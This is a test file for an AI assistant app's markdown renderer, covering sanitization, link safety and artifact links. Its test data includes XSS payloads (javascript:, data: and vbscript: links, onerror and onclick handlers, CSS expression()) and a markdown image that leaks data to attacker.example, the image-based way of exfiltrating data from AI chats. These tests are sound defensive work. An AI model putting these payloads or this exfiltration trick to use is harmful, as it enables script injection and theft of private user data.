/// <reference lib="dom" />
// @vitest-environment-options {"url":"https://assistant.heyditto.ai/"}
import { useLocation } from "@solidjs/router"
import { TestRouter } from "@/test/renderWithRouter"
import { createSignal, flush } from "solid-js"
import { fireEvent, render, screen, waitFor } from "@solidjs/testing-library"
import { beforeEach, describe, expect, it, vi } from "vitest"
import { liveDocumentHandlerParses } from "@/lib/liveDocumentParsing.testing"

const fileMetadata = vi.hoisted(() => ({ title: (): string => "photo.png" }))
vi.mock("@/hooks/useAgentArtifacts", () => ({
  useAgentArtifactPreview: () => ({
    isSuccess: true,
    get data() {
      return { artifact: { title: fileMetadata.title() } }
    },
  }),
}))
vi.mock("@/hooks/useThreads", () => ({
  useThreads: () => ({ activeThreadId: () => "main" }),
}))
vi.mock("@/components/ArtifactMentionPreview", () => ({
  ArtifactMentionPreview: (props: { id: string }) => (
    <span data-testid="file-preview">{props.id}</span>
  ),
}))
const viewArtifactMock = vi.fn()
/** Wraps text in an inline code span (a backtick is U+0060). */
const inCode = (text: string) => "\u0060" + text + "\u0060"
const openArtifactName = new RegExp("Open artifact")

vi.mock("@/hooks/useArtifactViewer", () => ({
  useArtifactViewer: () => ({
    viewArtifact: viewArtifactMock,
  }),
}))

vi.mock("@/hooks/useMemoryViewer", () => ({
  useMemoryViewer: () => ({
    viewMemory: vi.fn(),
  }),
}))

vi.mock("@/hooks/useSubjectViewer", () => ({
  useSubjectViewer: () => ({
    viewSubjectById: vi.fn(),
  }),
}))

const copyTextToClipboardMock = vi.hoisted(() =>
  vi.fn((_text: string) => Promise.resolve(true))
)
const memoryShareState = vi.hoisted(() => ({
  value: {
    isSuccess: true,
    isError: false,
    data: { shareId: "Ab3xYz9K2m", title: "Garden plan" } as
      | { shareId: string; title: string }
      | null
      | undefined,
  },
}))
vi.mock("@/hooks/useMemoryShare", () => ({
  useMemoryShare: () => memoryShareState.value,
}))
const workflowNames = vi.hoisted(() => ({
  value: {} as Record<string, string>,
}))
vi.mock("@/hooks/useWorkflowMentionName", () => ({
  useWorkflowMentionName: (id: () => string) => () => workflowNames.value[id()],
}))
const agentNames = vi.hoisted(() => ({
  value: {} as Record<string, string>,
}))
vi.mock("@/hooks/useAgentMentionName", () => ({
  useAgentMentionName: (id: () => string) => () => agentNames.value[id()],
}))
vi.mock("@/lib/clipboard", () => ({
  copyTextToClipboard: copyTextToClipboardMock,
}))

vi.mock("@/lib/haptics", () => ({
  HapticPattern: { Light: "light" },
  triggerHaptic: vi.fn(),
}))

import DOMPurify from "dompurify"
import { Lexer, marked } from "marked"
import { BlockHtmlCache } from "@/lib/markdownBlocks"
import { closeStreamingMarkdown } from "@/lib/streamingMarkdown"
import MarkdownRenderer, {
  copyButtonPayload,
  getAccessibleLinkText,
  renderLinkText,
  renderMarkdownBlocks,
  renderSafeStyledHtml,
} from "./MarkdownRenderer"
import { getAPIBaseURL } from "@/lib/apiBase"

describe("persisted editor formatting", () => {
  it.each(["1", "1.15", "1.5", "2", "3"])(
    "retains paragraph line height %s through sanitization and rendering",
    (lineHeight) => {
      const source = `<p style="line-height: ${lineHeight}; text-align: center"><strong>Spaced paragraph</strong></p>`
      const sanitized = renderSafeStyledHtml(source)
      expect(renderSafeStyledHtml(sanitized)).toBe(sanitized)
      render(() => <MarkdownRenderer>{sanitized}</MarkdownRenderer>)
      expect(screen.getByText("Spaced paragraph").closest("p")).toHaveStyle({
        "line-height": lineHeight,
        "text-align": "center",
      })
    }
  )

  it.each([
    "0",
    "-1",
    "0.5",
    "3.1",
    "10",
    "24px",
    "150%",
    "calc(1 + 1)",
    "url(https://example.com)",
  ])(
    "rejects unsupported line height %s while preserving content",
    (lineHeight) => {
      const sanitized = renderSafeStyledHtml(
        `<p style="line-height: ${lineHeight}">Preserved paragraph</p>`
      )
      expect(sanitized).not.toContain("line-height")
      expect(sanitized).toContain("Preserved paragraph")
    }
  )

  it.each([8, 32, 48, 96])(
    "retains a %ipx document font through sanitization and rendering",
    (size) => {
      const source = `<h1 style="font-size: ${size}px">Document heading</h1>`
      const sanitized = renderSafeStyledHtml(source)
      expect(renderSafeStyledHtml(sanitized)).toBe(sanitized)
      render(() => <MarkdownRenderer>{sanitized}</MarkdownRenderer>)
      expect(
        screen.getByRole("heading", { name: "Document heading" })
      ).toHaveStyle({ "font-size": `${size}px` })
    }
  )

  it.each([
    "0",
    "0px",
    "7px",
    "97px",
    "999px",
    "-12px",
    "expression(alert(1))",
    "url(https://example.com/font)",
    "calc(32px * 99)",
  ])(
    "rejects an unsupported font size %s without removing the text",
    (size) => {
      const template = document.createElement("template")
      template.innerHTML = renderSafeStyledHtml(
        `<span style="font-size: ${size}">Preserved text</span>`
      )
      expect(
        template.content.querySelector("span")?.getAttribute("style")
      ).toBeNull()
      expect(template.content.textContent).toBe("Preserved text")
    }
  )

  it("retains styled paragraphs, links, lists and tables across sanitization", () => {
    const source = `<div><h2 style="font-family: Georgia; text-align: center">Heading</h2><p style="font-family: 'Courier New', monospace; font-size: 18px; text-align: justify"><u>Underlined</u> <s>Removed</s> <a href="https://example.com/report" title="Read report">Report</a></p><ol start="3"><li style="text-align: right">Third</li></ol><table><thead><tr><th style="text-align: left">Name</th></tr></thead><tbody><tr><td style="text-align: center"><code>Ada</code></td></tr></tbody></table><blockquote>Quote</blockquote><pre><code>&lt;script&gt;literal&lt;/script&gt;</code></pre><hr></div>`
    const sanitized = renderSafeStyledHtml(source)
    expect(renderSafeStyledHtml(sanitized)).toBe(sanitized)
    render(() => <MarkdownRenderer>{sanitized}</MarkdownRenderer>)
    expect(screen.getByRole("heading", { name: "Heading" })).toHaveStyle({
      "font-family": "Georgia",
      "text-align": "center",
    })
    const paragraph = screen.getByText("Underlined").closest("p")!
    expect(paragraph).toHaveStyle({
      "font-size": "18px",
      "text-align": "justify",
    })
    expect(paragraph.style.fontFamily).toContain("Courier New")
    expect(screen.getByText("Underlined").tagName).toBe("U")
    expect(screen.getByText("Removed").tagName).toBe("S")
    expect(screen.getByRole("link", { name: "Report" })).toHaveAttribute(
      "rel",
      "noopener noreferrer"
    )
    expect(screen.getByRole("list")).toHaveAttribute("start", "3")
    expect(screen.getByRole("cell", { name: "Ada" })).toHaveStyle({
      "text-align": "center",
    })
    expect(screen.getByText("<script>literal</script>").tagName).toBe("CODE")
  })

  it.each([
    "Arial",
    "Georgia",
    '"Courier New"',
    "system-ui",
    "serif",
    "sans-serif",
    "monospace",
  ])("accepts the supported font %s and escaped strike markup", (family) => {
    const source =
      `<div style="font-family: ${family.replace(/"/g, "&quot;")}; text-align: right"><del>Old</del> <strike>Older</strike></div>`
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;")
    render(() => <MarkdownRenderer>{source}</MarkdownRenderer>)
    const block = screen.getByText("Old").parentElement!
    expect(block.style.fontFamily.toLowerCase()).toContain(
      family.replace(/"/g, "").toLowerCase()
    )
    expect(block.style.textAlign).toBe("right")
    expect(screen.getByText("Old").tagName).toBe("DEL")
    expect(screen.getByText("Older").tagName).toBe("STRIKE")
  })

  it("keeps the existing link policy and rejects unsafe style and attributes", () => {
    const source = `<div style="font-family: Arial, fantasy; text-align: expression(alert(1)); font-size: 99px; position: fixed; background-image: url(https://example.com/track)"><p onclick="alert(1)" data-danger="x" style="text-align: left">Safe <a href="javascript:alert(1)" onclick="alert(2)">Bad</a> <a href="data:text/html,bad">Data</a> <a href="mailto:hello@example.com" target="_self" rel="opener" title="&quot; onmouseover=&quot;bad">Mail</a></p><ol start="-1"><li>Item</li></ol><img src="x" onerror="alert(1)"><iframe src="https://example.com"></iframe></div>`
    const template = document.createElement("template")
    const sanitized = renderSafeStyledHtml(source)
    template.innerHTML = renderSafeStyledHtml(sanitized)
    expect(
      template.content.querySelector("div")?.getAttribute("style")
    ).toBeNull()
    expect(template.content.querySelector("p")?.style.textAlign).toBe("left")
    expect(template.content.querySelectorAll("a")).toHaveLength(1)
    const link = template.content.querySelector("a")!
    expect(link.getAttribute("href")).toBe("mailto:hello@example.com")
    expect(link.getAttribute("target")).toBe("_blank")
    expect(link.getAttribute("rel")).toBe("noopener noreferrer")
    expect(link.getAttribute("title")).toBe('" onmouseover="bad')
    expect(
      template.content.querySelector(
        "[onclick], [onmouseover], [onerror], [data-danger], img, iframe, ol[start]"
      )
    ).toBeNull()
  })

  it("preserves atomic Ditto link identity in styled blocks without trusting attributes", async () => {
    const source = `<p style="text-align: center">Read <a href="ditto://artifact/agent-9/file-12" onclick="alert(1)"><strong>Brief</strong></a></p>`
    const sanitized = renderSafeStyledHtml(source)
    expect(renderSafeStyledHtml(sanitized)).toBe(sanitized)
    render(() => <MarkdownRenderer>{sanitized}</MarkdownRenderer>)
    const link = screen.getByRole("button", { name: "Open artifact: Brief" })
    expect(link).toHaveAttribute("data-agentid", "agent-9")
    expect(link).toHaveAttribute("data-artifactid", "file-12")
    expect(link).not.toHaveAttribute("onclick")
    fireEvent.click(link)
    await waitFor(() =>
      expect(viewArtifactMock).toHaveBeenCalledWith("file-12", "agent-9")
    )
  })
})

describe("MarkdownRenderer link text formatting", () => {
  beforeEach(() => {
    viewArtifactMock.mockClear()
  })
  it("renders fenced code blocks with language labels and copy controls", () => {
    const source = "```tsx\nconst value = 1\n```"

    render(() => <MarkdownRenderer>{source}</MarkdownRenderer>)

    expect(screen.getByText("tsx")).toHaveClass("code-language-label")
    expect(
      screen.getByRole("button", { name: "Copy code to clipboard" })
    ).toBeInTheDocument()
    expect(document.querySelector("code.language-tsx")?.textContent).toBe(
      "const value = 1"
    )
  })

  it("renders blockquotes with a copy button carrying the quote's plain text", () => {
    const source = "> **Bold** quote line\n> second line"

    render(() => <MarkdownRenderer>{source}</MarkdownRenderer>)

    const button = screen.getByRole("button", {
      name: "Copy quote to clipboard",
    })
    expect(button).toHaveClass("quote-copy-button")
    // The payload is rendered plain text, not raw markdown
    expect(copyButtonPayload(button)).toBe("Bold quote line\nsecond line")
    expect(
      document.querySelector(".blockquote-wrapper > blockquote")
    ).toBeInTheDocument()
  })

  it("renders app and MCP mentions with readable labels and icons", () => {
    render(() => (
      <MarkdownRenderer>
        {"Use @app:notion with @mcp:linear-tools-a1b2c3d4"}
      </MarkdownRenderer>
    ))

    expect(screen.getByLabelText("App: Notion")).toHaveClass(
      "integration-mention-app"
    )
    expect(screen.getByLabelText("MCP server: Linear Tools")).toHaveClass(
      "integration-mention-mcp"
    )
    expect(
      screen.getByLabelText("App: Notion").querySelector("svg")
    ).toBeInTheDocument()
  })

  it("renders persisted repo mentions as compact GitHub links", () => {
    render(() => (
      <MarkdownRenderer>
        {"Review @repo:ditto-assistant/landing-astro"}
      </MarkdownRenderer>
    ))

    const mention = screen.getByLabelText(
      "GitHub repository: ditto-assistant/landing-astro"
    )
    expect(mention).toHaveTextContent("ditto-assistant/landing-astro")
    expect(mention).toHaveAttribute(
      "href",
      "https://github.com/ditto-assistant/landing-astro"
    )
    expect(mention).not.toHaveTextContent("@repo:")
  })

  it("uses a bundled brand icon for common Google app mentions", () => {
    render(() => (
      <MarkdownRenderer>{"Check @app:googlecalendar"}</MarkdownRenderer>
    ))

    const mention = screen.getByLabelText("App: Google Calendar")
    expect(mention).toHaveTextContent("Google Calendar")
    expect(mention.querySelector("svg")).toBeInTheDocument()
    expect(mention.querySelector("img")).not.toBeInTheDocument()
  })

  it("uses the same bundled LinkedIn icon as the composer", () => {
    render(() => <MarkdownRenderer>{"Search @app:linkedin"}</MarkdownRenderer>)

    const mention = screen.getByLabelText("App: LinkedIn")
    expect(mention).toHaveTextContent("LinkedIn")
    expect(
      mention.querySelector('svg rect[fill="#0A66C2"]')
    ).toBeInTheDocument()
  })

  it("copies multi-paragraph quotes with paragraph breaks preserved", () => {
    const source = "> First paragraph\n>\n> Second paragraph"

    render(() => <MarkdownRenderer>{source}</MarkdownRenderer>)

    const button = screen.getByRole("button", {
      name: "Copy quote to clipboard",
    })
    expect(copyButtonPayload(button)).toBe(
      "First paragraph\n\nSecond paragraph"
    )
  })

  it("nests blockquote copy buttons per quote level", () => {
    const source = "> outer quote\n>\n> > inner quote"

    render(() => <MarkdownRenderer>{source}</MarkdownRenderer>)

    const buttons = screen.getAllByRole("button", {
      name: "Copy quote to clipboard",
    })
    // Outer button copies the whole quote including the nested one; the
    // nested button exists in markup but is hidden by CSS.
    expect(copyButtonPayload(buttons[0])).toContain("outer quote")
    expect(copyButtonPayload(buttons[0])).toContain("inner quote")
    expect(copyButtonPayload(buttons[1])).toBe("inner quote")
  })

  it("renders escaped safe styled HTML in markdown artifacts", () => {
    const source =
      "&lt;div style=&quot;color: #f0d020; font-style: italic;&quot;&gt;Legacy glow&lt;/div&gt;"

    render(() => <MarkdownRenderer>{source}</MarkdownRenderer>)

    const styledBlock = screen.getByText("Legacy glow")
    expect(styledBlock.tagName).toBe("DIV")
    expect(styledBlock).toHaveClass("markdown-html-block")
    expect(styledBlock).toHaveStyle({
      color: "#f0d020",
      "font-style": "italic",
    })
  })

  it("keeps safe gradient text styles and strips unsafe attributes", () => {
    const source =
      "&lt;span onclick=&quot;alert(1)&quot; style=&quot;background: linear-gradient(90deg, #f00, #0ff); -webkit-background-clip: text; background-clip: text; color: transparent; font-weight: bold;&quot;&gt;Styled text&lt;/span&gt;"

    render(() => <MarkdownRenderer>{source}</MarkdownRenderer>)

    const styledText = screen.getByText("Styled text")
    expect(styledText).toHaveClass("markdown-html-inline")
    expect(styledText).not.toHaveAttribute("onclick")
    expect(styledText.getAttribute("style")).toBe(
      "background: linear-gradient(90deg, #f00, #0ff); -webkit-background-clip: text; background-clip: text; color: transparent; font-weight: bold"
    )
  })

  it("keeps inline styled HTML and the text after it where they were written", () => {
    const { container } = render(() => (
      <MarkdownRenderer>
        {
          'Status: <span style="color: #c00">blocked</span> and <b>bold html</b>.'
        }
      </MarkdownRenderer>
    ))
    const paragraph = container.querySelector(".markdown-content p")!
    expect(paragraph.innerHTML).toBe(
      'Status: <span class="markdown-html-inline" style="color: #c00">blocked</span> and <b>bold html</b>.'
    )
  })

  it("renders an inline raw link around its text and drops unsafe ones", () => {
    const { container } = render(() => (
      <MarkdownRenderer>
        {
          'Read <a href="https://example.com/guide">the guide</a> or <a href="javascript:alert(1)">this</a>.'
        }
      </MarkdownRenderer>
    ))
    const links = container.querySelectorAll(".markdown-content a")
    expect(links).toHaveLength(1)
    expect(links[0]).toHaveTextContent("the guide")
    expect(links[0]).toHaveAttribute("href", "https://example.com/guide")
    expect(container.querySelector(".markdown-content p")).toHaveTextContent(
      "Read the guide or this."
    )
  })

  it("keeps a styled div written mid-line around its own text", () => {
    const { container } = render(() => (
      <MarkdownRenderer>
        {'Before <div style="color: #c00">styled</div> after'}
      </MarkdownRenderer>
    ))
    const block = container.querySelector(
      ".markdown-content .markdown-html-block"
    )
    expect(block).toHaveTextContent(/^styled$/)
    expect(block).toHaveStyle({ color: "#c00" })
    expect(container.querySelector(".markdown-content")).toHaveTextContent(
      "Before styled after"
    )
  })

  it("keeps an unclosed inline tag inside its own block", () => {
    const { container } = render(() => (
      <MarkdownRenderer>
        {'One <span style="color: #c00">open\n\nTwo plain'}
      </MarkdownRenderer>
    ))
    const paragraphs = container.querySelectorAll(".markdown-content p")
    expect(paragraphs).toHaveLength(2)
    expect(paragraphs[1]!.innerHTML).toBe("Two plain")
  })

  it("renders bold and italic markup inside custom memory links", () => {
    render(() => (
      <MarkdownRenderer>
        {"[**Important** *memory*](ditto://memory/pair-123)"}
      </MarkdownRenderer>
    ))

    const button = screen.getByRole("button", {
      name: "View memory: Important memory",
    })

    expect(button.querySelector("strong")?.textContent).toBe("Important")
    expect(button.querySelector("em")?.textContent).toBe("memory")
    expect(button.textContent).toContain("Important")
    expect(button.textContent).toContain("memory")
  })

  it("renders underline markup inside custom memory links", () => {
    const underlinedMemoryLink =
      "[" + "<u>Underlined memory</u>" + "](ditto://memory/pair-underline)"

    render(() => <MarkdownRenderer>{underlinedMemoryLink}</MarkdownRenderer>)

    const button = screen.getByRole("button", {
      name: "View memory: Underlined memory",
    })

    expect(button.querySelector("u")?.textContent).toBe("Underlined memory")
  })

  it("renders bold and italic markup inside custom subject links", () => {
    render(() => (
      <MarkdownRenderer>
        {"[**Core** *subject*](ditto://subject/subj-123)"}
      </MarkdownRenderer>
    ))

    const button = screen.getByRole("button", {
      name: "View subject: Core subject",
    })

    expect(button.querySelector("strong")?.textContent).toBe("Core")
    expect(button.querySelector("em")?.textContent).toBe("subject")
  })

  it("renders nested underline markup inside custom subject links", () => {
    const underlinedSubjectLink =
      "[" +
      "<u>**Bolded and Underlined Subject Link**</u>" +
      "](ditto://subject/subj-underline)"

    render(() => <MarkdownRenderer>{underlinedSubjectLink}</MarkdownRenderer>)

    const button = screen.getByRole("button", {
      name: "View subject: Bolded and Underlined Subject Link",
    })

    expect(button.querySelector("u strong")?.textContent).toBe(
      "Bolded and Underlined Subject Link"
    )
  })

  it("renders artifact links from Ditto protocol URLs", () => {
    render(() => (
      <MarkdownRenderer>
        {"[**Finals** plan](ditto://artifact/main/artifact-study-plan)"}
      </MarkdownRenderer>
    ))

    const button = screen.getByRole("button", {
      name: "Open artifact: Finals plan",
    })

    expect(button).toHaveAttribute("data-artifactid", "artifact-study-plan")
    expect(button).toHaveAttribute("data-agentid", "main")
    expect(button.querySelector("strong")?.textContent).toBe("Finals")
  })

  it("opens nested artifact link content in the artifact viewer", () => {
    render(() => (
      <MarkdownRenderer>
        {"[**Study** plan](ditto://artifact/main/artifact-study-plan)"}
      </MarkdownRenderer>
    ))

    const button = screen.getByRole("button", {
      name: "Open artifact: Study plan",
    })

    fireEvent.click(button.querySelector("strong")!)

    expect(viewArtifactMock).toHaveBeenCalledTimes(1)
    expect(viewArtifactMock).toHaveBeenCalledWith("artifact-study-plan", "main")
  })

  it("opens the artifact viewer without an agent id for single-segment URLs", () => {
    render(() => (
      <MarkdownRenderer>
        {"[Note](ditto://artifact/artifact-note)"}
      </MarkdownRenderer>
    ))

    const button = screen.getByRole("button", {
      name: "Open artifact: Note",
    })

    fireEvent.click(button)

    expect(viewArtifactMock).toHaveBeenCalledTimes(1)
    expect(viewArtifactMock).toHaveBeenCalledWith("artifact-note")
  })

  // FB-148: models sometimes wrap a Ditto link in backticks or put https://
  // in front of it. Either way the reader must still be able to open it.
  it("opens a whole markdown artifact link wrapped in a code span", () => {
    render(() => (
      <MarkdownRenderer>
        {"Here it is: " +
          inCode("[Trip plan](ditto://artifact/main/trip-plan)")}
      </MarkdownRenderer>
    ))

    const button = screen.getByRole("button", {
      name: "Open artifact: Trip plan",
    })
    expect(document.querySelector("code")).toBeNull()

    fireEvent.click(button)

    expect(viewArtifactMock).toHaveBeenCalledWith("trip-plan", "main")
  })

  it("opens a bare artifact URI wrapped in a code span", () => {
    render(() => (
      <MarkdownRenderer>
        {"Open " + inCode("ditto://artifact/main/trip-plan")}
      </MarkdownRenderer>
    ))

    const button = screen.getByRole("button", {
      name: "Open artifact: Open artifact",
    })
    fireEvent.click(button)

    expect(viewArtifactMock).toHaveBeenCalledWith("trip-plan", "main")
  })

  it("opens an artifact link written with https:// in front of ditto://", () => {
    render(() => (
      <MarkdownRenderer>
        {"[Trip plan](https://ditto://artifact/main/trip-plan)"}
      </MarkdownRenderer>
    ))

    expect(screen.queryByRole("link")).toBeNull()
    fireEvent.click(
      screen.getByRole("button", { name: "Open artifact: Trip plan" })
    )

    expect(viewArtifactMock).toHaveBeenCalledWith("trip-plan", "main")
  })

  it("keeps a templated Ditto link format in a code span as code", () => {
    const source =
      "Links look like " + inCode("ditto://artifact/{agentID}/{artifactID}")
    render(() => <MarkdownRenderer>{source}</MarkdownRenderer>)

    expect(screen.queryByRole("button", { name: openArtifactName })).toBeNull()
    expect(document.querySelector("code")?.textContent).toBe(
      "ditto://artifact/{agentID}/{artifactID}"
    )
  })

  it("keeps code that merely mentions a Ditto link as code", () => {
    const source = inCode("fetch('ditto://artifact/main/trip-plan')")
    render(() => <MarkdownRenderer>{source}</MarkdownRenderer>)

    expect(screen.queryByRole("button", { name: openArtifactName })).toBeNull()
    expect(document.querySelector("code")).not.toBeNull()
  })

  it("keeps ordinary external links as secure new-tab anchors", () => {
    render(() => (
      <MarkdownRenderer>{"[Ditto](https://www.heyditto.ai/)"}</MarkdownRenderer>
    ))

    const link = screen.getByRole("link", { name: "Ditto" })
    expect(link).toHaveAttribute("href", "https://www.heyditto.ai/")
    expect(link).toHaveAttribute("target", "_blank")
    expect(link).toHaveAttribute("rel", "noopener noreferrer")
    expect(viewArtifactMock).not.toHaveBeenCalled()
  })

  it.each([
    { desktop: true, href: "/chat?graph=team#answer", follow: true },
    { desktop: true, href: "/chat/", follow: true },
    { desktop: true, href: "/chat/thread-42/edit", follow: false },
    { desktop: false, href: "/chat", follow: false },
    {
      desktop: true,
      href: "https://app.heyditto.ai/chat?graph=team#answer",
      follow: true,
    },
    { desktop: true, href: "/chat/thread-42?graph=team#answer", follow: true },
    {
      desktop: false,
      href: "/chat/thread-42?graph=team#answer",
      follow: false,
    },
    {
      desktop: true,
      href: "https://app.heyditto.ai/chat/thread-42?graph=team#answer",
      follow: true,
    },
    {
      desktop: false,
      href: "https://app.heyditto.ai/chat/thread-42",
      follow: false,
    },
    {
      desktop: true,
      href: "https://staging-app.heyditto.ai/chat/thread-42",
      follow: false,
    },
    {
      desktop: true,
      href: "https://example.com/chat/thread-42",
      follow: false,
    },
    {
      desktop: true,
      href: "https://app.heyditto.ai/files/docs?artifact=file-42&owner=main#notes",
      follow: true,
    },
    {
      desktop: false,
      href: "/files/docs?artifact=file-42&owner=main",
      follow: false,
    },
    {
      desktop: true,
      href: "/files/tasks?artifact=file-42",
      follow: false,
    },
    { desktop: true, href: "/files/docs", follow: false },
    { desktop: true, href: "/settings/apps", follow: false },
    {
      desktop: true,
      href: "/connections/apps?connect=notion&connectSource=composio#review",
      follow: true,
    },
    {
      desktop: true,
      href: "https://app.heyditto.ai/settings/apps?connect=notion&connectSource=composio#review",
      follow: true,
    },
    {
      desktop: false,
      href: "/connections/apps?connect=notion&connectSource=composio",
      follow: false,
    },
    {
      desktop: true,
      href: "https://staging-app.heyditto.ai/settings/apps?connect=notion&connectSource=composio",
      follow: false,
    },
    {
      desktop: true,
      href: "/settings/apps?connect=notion&connectSource=composio&composio_connection=complete",
      follow: false,
    },
    {
      desktop: true,
      href: "/connections/apps?connect=mcp-linear&connectSource=ditto",
      follow: false,
    },
    {
      desktop: true,
      href: "/connections/apps?connect=notion%2Fother&connectSource=composio",
      follow: false,
    },
    {
      desktop: true,
      href: "/settings/apps?connect=notion&connectSource=composio&connectSource=ditto",
      follow: false,
    },
    {
      desktop: true,
      href: "/settings/apps?connect=notion&connectSource=composio&connect=gmail",
      follow: false,
    },
    {
      desktop: true,
      href: "/settings/workflows?r=weekly&run=run-42#review",
      follow: true,
    },
    {
      desktop: true,
      href: "https://app.heyditto.ai/ai/workflows?draft=weekly",
      follow: true,
    },
    {
      desktop: true,
      href: "/settings/recipes?r=weekly&run=run-42",
      follow: true,
    },
    {
      desktop: true,
      href: "/customize/workflows?r=weekly",
      follow: true,
    },
    {
      desktop: false,
      href: "/settings/workflows?r=weekly&run=run-42",
      follow: false,
    },
    {
      desktop: true,
      href: "https://staging-app.heyditto.ai/settings/workflows?r=weekly",
      follow: false,
    },
    {
      desktop: true,
      href: "/settings/workflows/edit",
      follow: false,
    },
    {
      desktop: true,
      href: "https://app.heyditto.ai/talk/@peyton/agent_main?ref=share#agent",
      follow: true,
    },
    { desktop: true, href: "/talk/@peyton", follow: true },
    { desktop: true, href: "/talk/@peyton/agent_main/edit", follow: false },
    { desktop: false, href: "/talk/@peyton/agent_main", follow: false },
    {
      desktop: true,
      href: "https://share.heyditto.ai/talk/@peyton/agent_main",
      follow: false,
    },
    {
      desktop: true,
      href: "/companies/join/team-42#invite",
      follow: true,
    },
    {
      desktop: true,
      href: `https://app.heyditto.ai/companies/join/team-42?apiBase=${encodeURIComponent(getAPIBaseURL())}`,
      follow: true,
    },
    {
      desktop: true,
      href: `/companies/join/team-42?apiBase=${getAPIBaseURL() === "https://api.heyditto.ai" ? "https://staging-api.heyditto.ai" : "https://api.heyditto.ai"}`,
      follow: false,
    },
    {
      desktop: false,
      href: "/companies/join/team-42",
      follow: false,
    },
    {
      desktop: true,
      href: "https://staging-app.heyditto.ai/companies/join/team-42",
      follow: false,
    },
    { desktop: true, href: "/companies/join", follow: false },
    { desktop: true, href: "/companies/join/team-42/extra", follow: false },
    ...[
      "/chat",
      "/chat/thread-42",
      "/files/docs?artifact=file-42&owner=main",
      "/talk/@peyton/agent_main",
      "/settings/workflows?recipe=weekly-review",
      "/connections/apps?connect=notion&connectSource=composio",
    ].map((path) => ({
      desktop: true,
      href: `${path}${path.includes("?") ? "&" : "?"}apiBase=${encodeURIComponent(getAPIBaseURL() === "https://api.heyditto.ai" ? "https://staging-api.heyditto.ai" : "https://api.heyditto.ai")}`,
      follow: false,
      deploymentChange: true,
    })),
    {
      desktop: true,
      href: `/chat?apiBase=${encodeURIComponent(getAPIBaseURL())}`,
      follow: true,
    },
    { desktop: true, href: "/chat/thread-42", metaKey: true, follow: false },
  ])(
    "routes supported plain desktop link clicks in the current deployment (%j)",
    async ({
      desktop,
      href,
      follow,
      metaKey,
      deploymentChange,
    }: {
      desktop: boolean
      href: string
      follow: boolean
      metaKey?: boolean
      deploymentChange?: boolean
    }) => {
      vi.stubGlobal(
        "dittoDesktop",
        desktop ? { platform: "electron" } : undefined
      )
      try {
        const Harness = () => {
          const location = useLocation()
          return (
            <>
              <MarkdownRenderer>{`[Open destination](${href})`}</MarkdownRenderer>
              <output data-testid="location">
                {location.pathname + location.search + location.hash}
              </output>
            </>
          )
        }
        render(() => (
          <TestRouter url="/" routes={[{ path: "*", component: Harness }]} />
        ))
        const link = screen.getByRole("link", { name: "Open destination" })
        expect(link).toHaveAttribute("target", "_blank")
        const defaultAllowed = fireEvent.click(link, { metaKey })
        if (deploymentChange) expect(defaultAllowed).toBe(true)
        if (follow) {
          expect(defaultAllowed).toBe(false)
          const { pathname, search, hash } = new URL(href, window.location.href)
          await waitFor(() =>
            expect(screen.getByTestId("location")).toHaveTextContent(
              pathname + search + hash
            )
          )
        } else {
          expect(screen.getByTestId("location").textContent).toBe("/")
        }
      } finally {
        vi.unstubAllGlobals()
      }
    }
  )

  it("blurs Ditto protocol artifact links before opening side panels", () => {
    render(() => (
      <MarkdownRenderer>
        {"[QA artifact](ditto://artifact/main/qa-artifact)"}
      </MarkdownRenderer>
    ))

    const button = screen.getByRole("button", {
      name: "Open artifact: QA artifact",
    })

    button.focus()
    expect(document.activeElement).toBe(button)

    fireEvent.click(button)

    expect(document.activeElement).not.toBe(button)
  })

  it("renders triple-slash Ditto links for compatibility", () => {
    render(() => (
      <MarkdownRenderer>
        {"[Memory](ditto:///memory/pair-music-recommendation)"}
      </MarkdownRenderer>
    ))

    const button = screen.getByRole("button", {
      name: "View memory: Memory",
    })

    expect(button).toHaveAttribute("data-pairid", "pair-music-recommendation")
  })

  it("renders javascript: links as plain text, not live anchors", () => {
    render(() => (
      <MarkdownRenderer>
        {"[open **me**](javascript:alert(1))"}
      </MarkdownRenderer>
    ))

    expect(screen.queryByRole("link")).not.toBeInTheDocument()
    expect(document.querySelector("a")).toBeNull()
    // The link text still renders (with emphasis), just not as a link.
    expect(screen.getByText("me").tagName).toBe("STRONG")
  })

  it("rejects data:, vbscript:, and mixed-case javascript: schemes", () => {
    const source = [
      "[d](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)",
      "[v](vbscript:msgbox)",
      "[j](JaVaScRiPt:alert(1))",
    ].join("\n\n")

    render(() => <MarkdownRenderer>{source}</MarkdownRenderer>)

    expect(document.querySelector("a")).toBeNull()
    expect(screen.getByText("d")).toBeInTheDocument()
    expect(screen.getByText("v")).toBeInTheDocument()
    expect(screen.getByText("j")).toBeInTheDocument()
  })

  it("keeps mailto: and relative links as anchors", () => {
    const source = "[mail](mailto:hi@heyditto.ai) and [rel](/settings)"

    render(() => <MarkdownRenderer>{source}</MarkdownRenderer>)

    expect(screen.getByRole("link", { name: "mail" })).toHaveAttribute(
      "href",
      "mailto:hi@heyditto.ai"
    )
    expect(screen.getByRole("link", { name: "rel" })).toHaveAttribute(
      "href",
      "/settings"
    )
  })

  it("drops images with non-http(s) sources, keeping the alt text", () => {
    render(() => (
      <MarkdownRenderer>{"![evil alt](javascript:alert(1))"}</MarkdownRenderer>
    ))

    expect(document.querySelector("img")).toBeNull()
    expect(screen.getByText("evil alt")).toBeInTheDocument()
  })

  it("keeps https images rendering normally", () => {
    render(() => (
      <MarkdownRenderer>
        {"![ok](https://cdn.heyditto.ai/pic.png)"}
      </MarkdownRenderer>
    ))

    const img = document.querySelector("img.markdown-image")
    expect(img).toHaveAttribute("src", "https://cdn.heyditto.ai/pic.png")
    expect(img).toHaveAttribute("referrerpolicy", "no-referrer")
  })

  it("defers third-party remote images behind a click-to-load gate (P2-5)", () => {
    render(() => (
      <MarkdownRenderer>
        {"![secret leak](https://attacker.example/exfil?d=private)"}
      </MarkdownRenderer>
    ))

    // Must NOT auto-load an <img> for an untrusted third-party host.
    expect(document.querySelector("img.markdown-image")).toBeNull()
    const btn = document.querySelector(
      "button.markdown-load-external-image"
    ) as HTMLButtonElement | null
    expect(btn).not.toBeNull()
    expect(btn?.textContent).toContain("attacker.example")

    // Clicking explicitly swaps in the <img> with no-referrer.
    fireEvent.click(btn!)
    const img = document.querySelector("img.markdown-image")
    expect(img).toHaveAttribute(
      "src",
      "https://attacker.example/exfil?d=private"
    )
    expect(img).toHaveAttribute("referrerpolicy", "no-referrer")
  })

